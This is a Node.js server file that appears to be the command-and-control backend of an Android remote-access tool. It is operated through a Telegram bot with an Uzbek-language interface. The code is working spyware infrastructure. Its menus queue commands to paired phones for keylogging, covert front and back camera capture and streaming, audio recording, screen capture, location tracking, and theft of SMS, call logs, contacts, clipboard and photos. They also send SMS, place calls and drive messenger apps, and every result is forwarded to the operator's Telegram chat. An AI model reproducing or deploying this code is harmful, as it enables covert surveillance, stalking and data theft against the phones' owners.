const express = require('express');
const cors = require('cors');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

const PORT = process.env.PORT || 10000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const RENDER_URL = process.env.RENDER_EXTERNAL_URL || 'https://phoneadmin2.onrender.com';

const devices = new Map();
const commands = new Map();
const results = new Map();

const pendingPrompt = new Map();     // chatId -> { deviceId, type }
const pendingAppAction = new Map();  // chatId -> { deviceId, action }
const lastApps = new Map();          // deviceId -> [{ label, pkg }]
const lastFiles = new Map();         // deviceId -> { dir, entries }

let bot = null;
let botReady = false;

function now() { return Date.now(); }
function makeToken() { return 'tok_' + Math.random().toString(36).slice(2) + now().toString(36); }

function findDeviceByToken(token) {
  if (!token) return null;
  for (const d of devices.values()) if (d.token === token) return d;
  return null;
}

function queueCmd(deviceId, command, args, chatId) {
  const q = commands.get(deviceId) || [];
  q.push({ command, args: args || {}, chatId: chatId || null, createdAt: now() });
  commands.set(deviceId, q);
}

function parseApps(text) {
  const apps = [];
  const lines = text.split('\n');
  for (let i = 0; i < lines.length; i++) {
    const m = lines[i].match(/^â¢\s+(.+)$/);
    if (m && lines[i + 1] && lines[i + 1].startsWith('  ')) {
      const pkg = lines[i + 1].trim();
      if (/^[a-zA-Z0-9_.]+$/.test(pkg)) apps.push({ label: m[1].trim(), pkg });
    }
  }
  return apps;
}

// ================== HEALTH ==================
app.get('/health', (req, res) => {
  res.status(200).json({ ok: true, bot: botReady ? 'running' : 'starting', devices: devices.size, ts: now() });
});

app.get('/', (req, res) => res.json({ ok: true, service: 'PhoneAdmin2', ts: now() }));

// ================== PAIR ==================
app.post('/api/pair', (req, res) => {
  try {
    const { model, android, deviceId } = req.body || {};
    const id = deviceId && String(deviceId).trim()
      ? String(deviceId).trim()
      : 'dev_' + now() + '_' + Math.random().toString(36).slice(2, 8);
    const token = makeToken();
    const existing = devices.get(id);
    devices.set(id, {
      deviceId: id, model: model || 'unknown', android: android || 'unknown',
      token, lastSeen: now(), online: true, createdAt: existing ? existing.createdAt : now()
    });
    console.log(`Pairing: ${id} ${model || ''} ${android || ''}`);
    res.json({ ok: true, deviceId: id, token });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

// ================== POLL ==================
app.get('/api/poll', (req, res) => {
  const auth = req.headers['authorization'] || '';
  const token = auth.replace(/^Bearer\s+/i, '').trim();
  const dev = findDeviceByToken(token);
  if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
  dev.lastSeen = now(); dev.online = true;

  const queue = commands.get(dev.deviceId) || [];
  const next = queue.shift() || null;
  if (queue.length) commands.set(dev.deviceId, queue); else commands.delete(dev.deviceId);

  if (!next) return res.json({ ok: true, command: '' });
  res.json({ ok: true, command: next.command, args: next.args || {}, chatId: next.chatId || null });
});

// ================== REPORT ==================
app.post('/api/report', async (req, res) => {
  try {
    const { token, result, chatId, mime, command } = req.body || {};
    const dev = findDeviceByToken(token);
    if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
    dev.lastSeen = now(); dev.online = true;

    const text = String(result || '');
    const list = results.get(dev.deviceId) || [];
    list.push({ result: text, mime: mime || null, command: command || null, createdAt: now() });
    if (list.length > 100) list.shift();
    results.set(dev.deviceId, list);

    if (!chatId || !bot || !botReady) return res.json({ ok: true });

    // photolist -> har bir rasmni getphoto orqali yuborish
    if (command === 'photolist') {
      const paths = text.split('\n').map(s => s.trim())
        .filter(s => s.length > 0 && !s.startsWith('Rasmlar') && !s.startsWith('Ruxsat'));
      if (!paths.length) {
        await bot.sendMessage(chatId, "ð¸ Rasmlar topilmadi yoki ruxsat yo'q.");
        return res.json({ ok: true });
      }
      const take = paths.slice(0, 30);
      for (const p of take) queueCmd(dev.deviceId, 'getphoto', { raw: p }, chatId);
      await bot.sendMessage(chatId, `ð¸ ${paths.length} rasm topildi. ${take.length} tasi yuborilmoqda...`);
      return res.json({ ok: true });
    }

    // allapps -> ilova tanlash tugmalari
    if (command === 'allapps') {
      const pend = pendingAppAction.get(chatId);
      if (pend && pend.deviceId === dev.deviceId) {
        const apps = parseApps(text);
        lastApps.set(dev.deviceId, apps.slice(0, 60));
        pendingAppAction.delete(chatId);
        if (!apps.length) {
          await bot.sendMessage(chatId, 'Ilovalar topilmadi.');
          return res.json({ ok: true });
        }
        const rows = [];
        const list2 = apps.slice(0, 40);
        for (let i = 0; i < list2.length; i += 2) {
          const row = [{ text: list2[i].label.slice(0, 28), callback_data: `appdo:${dev.deviceId}:${pend.action}:${i}` }];
          if (list2[i + 1]) row.push({ text: list2[i + 1].label.slice(0, 28), callback_data: `appdo:${dev.deviceId}:${pend.action}:${i + 1}` });
          rows.push(row);
        }
        rows.push([{ text: 'â¬ï¸ Orqaga', callback_data: `sel:${dev.deviceId}` }]);
        const actionText = pend.action === 'launch' ? 'ochish' : pend.action === 'block' ? 'bloklash' : 'blokdan chiqarish';
        await bot.sendMessage(chatId, `ð¦ Ilovani tanlang (${actionText}):`, { reply_markup: { inline_keyboard: rows } });
        return res.json({ ok: true });
      }
    }

    // files -> fayl brauzer tugmalari
    if (command === 'files') {
      const lines = text.split('\n');
      const head = (lines[0] || '').trim();
      if (!head.endsWith(':')) {
        await bot.sendMessage(chatId, `ð ${text.slice(0, 3500)}`);
        return res.json({ ok: true });
      }
      const dir = head.slice(0, -1);
      const entries = [];
      for (let i = 1; i < lines.length; i++) {
        const l = lines[i];
        if (l.startsWith('D ')) entries.push({ name: l.slice(2), isDir: true });
        else if (l.startsWith('F ')) entries.push({ name: l.slice(2), isDir: false });
      }
      lastFiles.set(dev.deviceId, { dir, entries });
      const rows = [];
      entries.slice(0, 30).forEach((e, idx) => {
        rows.push([{ text: (e.isDir ? 'ð ' : 'ð ') + e.name.slice(0, 40), callback_data: `fopen:${dev.deviceId}:${idx}` }]);
      });
      rows.push([{ text: 'â¬ï¸ Yuqoriga', callback_data: `fup:${dev.deviceId}` }]);
      rows.push([{ text: 'â¬ï¸ Media', callback_data: `dmenu:${dev.deviceId}:med` }]);
      await bot.sendMessage(chatId, `ð ${dir}\n${entries.length} ta element`, { reply_markup: { inline_keyboard: rows } });
      return res.json({ ok: true });
    }

    // keylog_dump -> text/plain fayl
    if (command === 'keylog_dump') {
      if (text.startsWith('DATA:text/plain:')) {
        const base64 = text.slice('DATA:text/plain:'.length);
        const buffer = Buffer.from(base64, 'base64');
        await bot.sendDocument(chatId, buffer, {
          caption: `ð Keylogger yozuvlari\nð± ${dev.model}`,
          filename: `keylog_${dev.deviceId.slice(-6)}_${Date.now()}.txt`
        });
      } else {
        await bot.sendMessage(chatId, `ð Keylogger dump: ${text.slice(0, 3500)}`);
      }
      return res.json({ ok: true });
    }

    // keylog_get -> maxsus format
    if (command === 'keylog_get') {
      const preview = text.length > 4000 ? text.slice(0, 4000) + '\n...[qisqartirildi]' : text;
      await bot.sendMessage(chatId, `ð KEYLOGGER\nð± ${dev.deviceId} (${dev.model})\nââââââââââ\n${preview}`);
      return res.json({ ok: true });
    }

    // keylog_on / keylog_off -> maxsus format
    if (command === 'keylog_on' || command === 'keylog_off') {
      const emoji = command === 'keylog_on' ? 'ð' : 'ð';
      await bot.sendMessage(chatId, `${emoji} ${text}`);
      return res.json({ ok: true });
    }

    // diag -> diagnostika maxsus format
    if (command === 'diag') {
      const preview = text.length > 4000 ? text.slice(0, 4000) + '\n...[qisqartirildi]' : text;
      await bot.sendMessage(chatId, `ð©º DIAGNOSTIKA\nð± ${dev.deviceId} (${dev.model})\nââââââââââ\n${preview}`);
      return res.json({ ok: true });
    }

    // msg_* -> Messenger buyruqlari uchun maxsus format
    if (command && command.startsWith('msg_')) {
      const preview = text.length > 4000 ? text.slice(0, 4000) + '\n...[qisqartirildi]' : text;
      const label = command.replace('msg_', 'ð¬ ').toUpperCase();
      await bot.sendMessage(chatId, `${label}\nð± ${dev.deviceId} (${dev.model})\nââââââââââ\n${preview}`);
      return res.json({ ok: true });
    }

    await sendToTelegram(chatId, dev, text, mime);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

async function sendToTelegram(chatId, dev, text, mime) {
  const header = `ð± ${dev.deviceId} (${dev.model})`;
  const isMedia = mime && (mime.startsWith('image/') || mime.startsWith('audio/') || mime === 'text/plain') && text.startsWith('DATA:');

  if (isMedia) {
    try {
      const first = text.indexOf(':');
      const second = text.indexOf(':', first + 1);
      const base64 = text.slice(second + 1);
      const buffer = Buffer.from(base64, 'base64');

      if (mime.startsWith('image/')) {
        await bot.sendPhoto(chatId, buffer, { caption: header, filename: `photo_${Date.now()}.jpg` });
      } else if (mime.startsWith('audio/')) {
        await bot.sendAudio(chatId, buffer, { caption: header, filename: `audio_${Date.now()}.m4a`, title: 'Recording' });
      } else {
        await bot.sendDocument(chatId, buffer, { caption: header, filename: `file_${Date.now()}.txt` });
      }
      return;
    } catch (e) {
      console.error('Media yuborish xato:', e.message);
    }
  }

  const preview = text.length > 3500 ? text.slice(0, 3500) + '\n...[qisqartirildi]' : text;
  await bot.sendMessage(chatId, `${header}\nââââââââââ\n${preview}`);
}

app.get('/api/devices', (req, res) => {
  const list = [];
  for (const d of devices.values()) {
    list.push({
      deviceId: d.deviceId, model: d.model, android: d.android,
      online: d.online && (now() - d.lastSeen < 120000), lastSeen: d.lastSeen
    });
  }
  res.json({ ok: true, devices: list });
});

app.post('/api/command', (req, res) => {
  try {
    const { deviceId, command, args, chatId } = req.body || {};
    const dev = devices.get(String(deviceId));
    if (!dev) return res.status(404).json({ ok: false, error: 'device not found' });
    queueCmd(dev.deviceId, String(command || ''), args || {}, chatId || null);
    res.json({ ok: true, queued: (commands.get(dev.deviceId) || []).length });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/results/:deviceId', (req, res) => {
  res.json({ ok: true, results: results.get(req.params.deviceId) || [] });
});

// ================== MENUS ==================
const B = (text, data) => ({ text, callback_data: data });

function deviceHomeMenu(deviceId) {
  return {
    inline_keyboard: [
      [B("ð Ma'lumot", `dmenu:${deviceId}:info`), B("ð¥ Kamera", `dmenu:${deviceId}:cam`)],
      [B("ð Ovoz", `dmenu:${deviceId}:aud`), B("ðº Ekran", `dmenu:${deviceId}:scr`)],
      [B("ð¼ Media", `dmenu:${deviceId}:med`), B("ð Aloqa", `dmenu:${deviceId}:com`)],
      [B("âï¸ Boshqaruv", `dmenu:${deviceId}:ctl`), B("ð Xavfsizlik", `dmenu:${deviceId}:sec`)],
      [B("ð Keylogger", `dmenu:${deviceId}:key`), B("ð©º Diagnostika", `dmenu:${deviceId}:sys`)],
      [B("ð¬ Messenjerlar", `dmenu:${deviceId}:msg`)],
      [B("â¬ï¸ Qurilmalar", 'menu:devices')]
    ]
  };
}

function sectionKeyboard(section, deviceId) {
  const r = (cmd) => `run:${deviceId}:${cmd}`;
  const back = B("â¬ï¸ Orqaga", `sel:${deviceId}`);
  switch (section) {
    case 'info':
      return [
        [B("â¡ Holat", r('status')), B("ð Batareya", r('battery'))],
        [B("ð± Qurilma", r('device')), B("ð¾ Xotira", r('storage'))],
        [B("ð Tarmoq", r('network')), B("ð¶ Wi-Fi", r('wifi'))],
        [B("ð¡ Wi-Fi tarmoqlar", r('wifinetworks')), B("ð Faollik", r('activity'))],
        [B("ð¯ Jarayonlar", r('processes')), B("ð Foydalanish", r('usage'))],
        [B("ð Ilovalar", r('apps')), B("ð¦ To'liq ro'yxat", r('allapps'))],
        [B("ð Bildirishnomalar", r('notifications'))],
        [back]
      ];
    case 'cam':
      return [
        [B("ð· Old kamera", r('frontcam')), B("ð¸ Orqa kamera", r('backcam'))],
        [B("ð 3 kadr oqim", r('livevideo')), B("â¶ï¸ Orqa oqim", r('camera_live_start'))],
        [B("â¶ï¸ Old oqim", r('camera_live_start_front')), B("â¹ Oqimni to'xtatish", r('camera_live_stop'))],
        [back]
      ];
    case 'aud':
      return [
        [B("ð Yozishni boshlash", r('record')), B("â¹ Yozishni to'xtatish", r('stop_record'))],
        [B("ð Budilnik yoqish", r('alarm_on')), B("â¹ Budilnikni o'chirish", r('alarm_off'))],
        [B("ð Ovozni o'chirish", r('mute'))],
        [B("ð 25%", `vol:${deviceId}:25`), B("ð 50%", `vol:${deviceId}:50`), B("ð 75%", `vol:${deviceId}:75`), B("ð 100%", `vol:${deviceId}:100`)],
        [back]
      ];
    case 'scr':
      return [
        [B("ðº Ekran ruxsati / yoqish", r('screen')), B("ð¼ Skrinshot", r('screenshot'))],
        [B("â¹ Ekran uzatishni to'xtatish", r('stop_screen'))],
        [back]
      ];
    case 'med':
      return [
        [B("ð¼ Barcha rasmlar", r('photolist')), B("ð¬ Videolar", r('videos'))],
        [B("ð Fayllar", r('files')), B("â¬ï¸ URL'dan yuklash", `ask:${deviceId}:dl`)],
        [back]
      ];
    case 'com':
      return [
        [B("ð Joylashuv", r('location')), B("â¹ Joylashuvni to'xtatish", r('stop_location'))],
        [B("ð Qo'ng'iroqlar tarixi", r('calls')), B("âï¸ SMS", r('sms'))],
        [B("ð¨ SMS to'liq", r('smsfull')), B("ð¥ Kontaktlar", r('contacts'))],
        [B("ð² Qo'ng'iroq qilish", `ask:${deviceId}:call`), B("ð¤ SMS yuborish", `ask:${deviceId}:sms`)],
        [back]
      ];
    case 'ctl':
      return [
        [B("ð¦ Chiroq yoqish", r('torch_on')), B("â¹ Chiroq o'chirish", r('torch_off'))],
        [B("ð³ 200ms", `vib:${deviceId}:200`), B("ð³ 500ms", `vib:${deviceId}:500`), B("ð³ 1000ms", `vib:${deviceId}:1000`)],
        [B("ð 0%", `vol:${deviceId}:0`), B("ð 25%", `vol:${deviceId}:25`), B("ð 50%", `vol:${deviceId}:50`), B("ð 75%", `vol:${deviceId}:75`), B("ð 100%", `vol:${deviceId}:100`)],
        [B("ð 10%", `bri:${deviceId}:10`), B("ð 25%", `bri:${deviceId}:25`), B("ð 50%", `bri:${deviceId}:50`), B("ð 75%", `bri:${deviceId}:75`), B("ð 100%", `bri:${deviceId}:100`)],
        [B("ð Clipboard olish", r('clipboard_get')), B("ð Clipboard o'rnatish", `ask:${deviceId}:clip`)],
        [B("ð URL ochish", `ask:${deviceId}:url`)],
        [back]
      ];
    case 'sec':
      return [
        [B("ð Qulflash", r('lock')), B("ð Qayta yuklash", r('reboot'))],
        [B("ð Ilovani ochish", `appreq:${deviceId}:launch`)],
        [B("ð« Ilovani bloklash", `appreq:${deviceId}:block`), B("â Blokdan chiqarish", `appreq:${deviceId}:unblock`)],
        [back]
      ];
    case 'key':
      return [
        [B("ð Yoqish", r('keylog_on')), B("ð O'chirish", r('keylog_off'))],
        [B("ð Yozuvlarni olish", r('keylog_get'))],
        [B("ð¾ Faylga saqlash", r('keylog_dump'))],
        [B("ð Tozalash", r('keylog_clear'))],
        [back]
      ];
    case 'sys':
      return [
        [B("ð©º Diagnostika", r('diag'))],
        [back]
      ];
    case 'msg':
      return [
        [B("ð Ekran matni", r('msg_screen')), B("ð Tugmalar", r('msg_buttons'))],
        [B("ð Tugma bosish", `ask:${deviceId}:msgclick`)],
        [B("ð Matn yozish", `ask:${deviceId}:msgtype`)],
        [B("ð Chat ochish", `ask:${deviceId}:msgopen`), B("ð¬ Chatlar", r('msg_list'))],
        [B("âï¸ Xabar yuborish", `ask:${deviceId}:msgsend`)],
        [B("â Avto ON", r('msg_auto_on')), B("â Avto OFF", r('msg_auto_off'))],
        [B("â Qoida", `ask:${deviceId}:msgrule`), B("ð Default", `ask:${deviceId}:msgdef`)],
        [B("ð JSON", r('msg_auto_json')), B("ð Tozalash", r('msg_auto_clear'))],
        [B("ð± Telefon boshqaruvi", `dmenu:${deviceId}:phone`)],
        [back]
      ];
    case 'phone':
      return [
        [B("ð¡ Ekranni yoqish", r('msg_power_on')), B("ð  Bosh ekran", r('msg_home'))],
        [B("â¬ï¸ Orqaga (Back)", r('msg_back')), B("ðª So'nggi ilovalar", r('msg_recents'))],
        [B("âï¸ Yorqinlik 100%", `bri:${deviceId}:100`), B("ð Ovoz 100%", `vol:${deviceId}:100`)],
        [B("ð¸ Skrinshot", r('screenshot')), B("ðº Ekran ruxsati", r('screen'))],
        [B("ð Ekran tugmalari", r('msg_buttons'))],
        [B("â¬ï¸ Orqaga", `dmenu:${deviceId}:msg`)]
      ];
    default:
      return deviceHomeMenu(deviceId).inline_keyboard;
  }
}

const PROMPTS = {
  url: { text: 'ð URL manzilini yuboring:', cmd: 'openurl' },
  call: { text: 'ð Telefon raqamni yuboring:', cmd: 'call' },
  sms: { text: "ð¤ SMS: raqam|matn ko'rinishida yuboring:", cmd: 'sendsms' },
  clip: { text: "ð Clipboardga yoziladigan matnni yuboring:", cmd: 'clipboard_set' },
  dl: { text: 'â¬ï¸ Fayl URL manzilini yuboring:', cmd: 'download' },
  msgopen: { text: 'ð Chat nomini yuboring (masalan: Telegram yoki Instagram):', cmd: 'msg_open' },
  msgsend: { text: 'âï¸ Yuboriladigan xabar matnini kiriting:', cmd: 'msg_send' },
  msgclick: { text: 'ð Tugma raqamini kiriting (masalan: 0, 1, 2...):', cmd: 'msg_click' },
  msgtype: { text: 'ð Matn maydoniga yoziladigan matnni kiriting:', cmd: 'msg_type' },
  msgrule: { text: "â Qoida: kalit|javob ko'rinishida yuboring:", cmd: 'msg_auto_set' },
  msgdef: { text: 'ð Default avto javob matnini kiriting:', cmd: 'msg_auto_default' }
};

// ================== BOT ==================
function registerHandlers(b) {
  const mainMenu = {
    inline_keyboard: [
      [B("ð± Qurilmalar", 'menu:devices'), B("ð Yangilash", 'menu:refresh')]
    ]
  };

  const deviceKeyboard = (list) => {
    const rows = list.slice(0, 8).map(d => ([{
      text: `${d.model} ${now() - d.lastSeen < 120000 ? 'ð¢' : 'âª'} (${d.deviceId.slice(-6)})`,
      callback_data: `sel:${d.deviceId}`
    }]));
    rows.push([B("â¬ï¸ Orqaga", 'menu:main')]);
    return { inline_keyboard: rows };
  };

  b.onText(/\/start|\/menu/, (msg) => {
    b.sendMessage(msg.chat.id, 'ð± PhoneAdmin menyu:', { reply_markup: mainMenu });
  });

  b.onText(/\/devices/, (msg) => {
    const list = Array.from(devices.values());
    if (!list.length) return b.sendMessage(msg.chat.id, 'Hozircha qurilma ulanmagan.');
    b.sendMessage(msg.chat.id, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
  });

  b.on('message', (msg) => {
    if (!msg.text || msg.text.startsWith('/')) return;
    const st = pendingPrompt.get(msg.chat.id);
    if (!st) return;
    pendingPrompt.delete(msg.chat.id);
    const p = PROMPTS[st.type];
    if (!p) return;
    queueCmd(st.deviceId, p.cmd, { raw: msg.text.trim() }, msg.chat.id);
    b.sendMessage(msg.chat.id, `â³ ${p.cmd} navbatga qo'yildi`);
  });

  b.on('callback_query', async (query) => {
    const data = query.data || '';
    const chatId = query.message.chat.id;
    b.answerCallbackQuery(query.id).catch(() => {});

    try {
      if (data === 'menu:main' || data === 'menu:refresh') {
        const list = Array.from(devices.values());
        return b.sendMessage(chatId, list.length ? `Qurilmalar (${list.length}):` : "Qurilmalar yo'q. APK'da Pair bosing.", {
          reply_markup: list.length ? deviceKeyboard(list) : mainMenu
        });
      }
      if (data === 'menu:devices') {
        const list = Array.from(devices.values());
        if (!list.length) return b.sendMessage(chatId, 'Hozircha qurilma ulanmagan.');
        return b.sendMessage(chatId, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
      }
      if (data.startsWith('sel:')) {
        const deviceId = data.slice(4);
        const dev = devices.get(deviceId);
        if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        return b.sendMessage(chatId,
          `ð± ${dev.deviceId}\nModel: ${dev.model}\nAndroid: ${dev.android}\nHolat: ${now() - dev.lastSeen < 120000 ? 'ð¢ online' : 'âª offline'}`,
          { reply_markup: deviceHomeMenu(deviceId) });
      }
      if (data.startsWith('dmenu:')) {
        const parts = data.split(':');
        const deviceId = parts[1], section = parts[2];
        const dev = devices.get(deviceId);
        if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        return b.sendMessage(chatId, `ð± ${dev.model} â menyu`, {
          reply_markup: { inline_keyboard: sectionKeyboard(section, deviceId) }
        });
      }
      if (data.startsWith('run:')) {
        const parts = data.split(':');
        const deviceId = parts[1], cmd = parts[2];
        const dev = devices.get(deviceId);
        if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        queueCmd(deviceId, cmd, {}, chatId);
        return b.sendMessage(chatId, `â³ ${cmd} â ${dev.model}`);
      }
      if (data.startsWith('vol:')) {
        const [, deviceId, val] = data.split(':');
        queueCmd(deviceId, 'volume', { raw: val }, chatId);
        return b.sendMessage(chatId, `â³ ð Ovoz ${val}%`);
      }
      if (data.startsWith('bri:')) {
        const [, deviceId, val] = data.split(':');
        queueCmd(deviceId, 'brightness', { raw: val }, chatId);
        return b.sendMessage(chatId, `â³ ð Yorqinlik ${val}%`);
      }
      if (data.startsWith('vib:')) {
        const [, deviceId, val] = data.split(':');
        queueCmd(deviceId, 'vibrate', { raw: val }, chatId);
        return b.sendMessage(chatId, `â³ ð³ Tebratish ${val}ms`);
      }
      if (data.startsWith('ask:')) {
        const parts = data.split(':');
        const deviceId = parts[1], type = parts[2];
        const p = PROMPTS[type];
        if (!p) return;
        pendingPrompt.set(chatId, { deviceId, type });
        return b.sendMessage(chatId, p.text, { reply_markup: { force_reply: true, selective: true } });
      }
      if (data.startsWith('appreq:')) {
        const parts = data.split(':');
        const deviceId = parts[1], action = parts[2];
        if (!devices.has(deviceId)) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        pendingAppAction.set(chatId, { deviceId, action });
        queueCmd(deviceId, 'allapps', {}, chatId);
        return b.sendMessage(chatId, "â³ Ilovalar ro'yxati olinmoqda...");
      }
      if (data.startsWith('appdo:')) {
        const parts = data.split(':');
        const deviceId = parts[1], action = parts[2], idx = parseInt(parts[3], 10);
        const apps = lastApps.get(deviceId) || [];
        const app = apps[idx];
        if (!app) return b.sendMessage(chatId, "Ilova topilmadi, qaytadan urinib ko'ring.");
        const cmd = action === 'launch' ? 'launch' : action === 'block' ? 'block' : 'unblock';
        queueCmd(deviceId, cmd, { raw: app.pkg }, chatId);
        return b.sendMessage(chatId, `â³ ${cmd}: ${app.label} (${app.pkg})`);
      }
      if (data.startsWith('fopen:')) {
        const parts = data.split(':');
        const deviceId = parts[1], idx = parseInt(parts[2], 10);
        const info = lastFiles.get(deviceId);
        if (!info) return b.sendMessage(chatId, "Ro'yxat eskirgan. Qaytadan 'Fayllar' ni bosing.");
        const e = info.entries[idx];
        if (!e) return b.sendMessage(chatId, 'Element topilmadi.');
        const full = info.dir.replace(/\/+$/, '') + '/' + e.name;
        if (e.isDir) {
          queueCmd(deviceId, 'files', { raw: full }, chatId);
          return b.sendMessage(chatId, `ð ${full}`);
        }
        const low = e.name.toLowerCase();
        if (low.endsWith('.jpg') || low.endsWith('.jpeg') || low.endsWith('.png') || low.endsWith('.webp')) {
          queueCmd(deviceId, 'getphoto', { raw: full }, chatId);
          return b.sendMessage(chatId, `ð¼ ${e.name} yuborilmoqda...`);
        }
        return b.sendMessage(chatId, `ð ${e.name} â rasm emas, ko'rsatib bo'lmaydi.`);
      }
      if (data.startsWith('fup:')) {
        const deviceId = data.split(':')[1];
        const info = lastFiles.get(deviceId);
        if (!info) return b.sendMessage(chatId, "Ro'yxat eskirgan.");
        let parent = info.dir.replace(/\/+$/, '');
        const slash = parent.lastIndexOf('/');
        parent = slash > 0 ? parent.slice(0, slash) : '/';
        queueCmd(deviceId, 'files', { raw: parent }, chatId);
        return b.sendMessage(chatId, `ð ${parent}`);
      }
    } catch (e) {
      console.error('Callback xato:', e.message);
    }
  });

  b.on('polling_error', (err) => console.error('Polling xato:', err.code || err.message));
  b.on('error', (err) => console.error('Bot xato:', err.code || err.message));
}

async function startBot() {
  if (!BOT_TOKEN) { console.error("BOT_TOKEN env yo'q"); return; }
  while (true) {
    try {
      console.log('Bot ishga tushmoqda...');
      bot = new TelegramBot(BOT_TOKEN, {
        polling: { interval: 2000, autoStart: true, params: { timeout: 30 } },
        request: { timeout: 45000 }
      });
      const me = await bot.getMe();
      console.log('Bot tayyor:', me.username);
      botReady = true;
      registerHandlers(bot);
      await new Promise(() => {});
    } catch (err) {
      botReady = false;
      console.error('Bot start xato:', err.code || err.message);
      if (bot) { try { await bot.stopPolling(); } catch (_) {} bot = null; }
    }
    console.log('5 soniyadan keyin qayta urinish...');
    await new Promise(r => setTimeout(r, 5000));
  }
}

setInterval(() => {
  const https = require('https');
  https.get(RENDER_URL + '/health', (res) => {
    console.log('Keep-alive:', res.statusCode);
  }).on('error', (e) => console.error('Keep-alive xato:', e.message));
}, 4 * 60 * 1000);

app.listen(PORT, '0.0.0.0', () => {
  console.log('PhoneAdmin backend ishlayapti: ' + PORT);
  setImmediate(() => startBot());
});
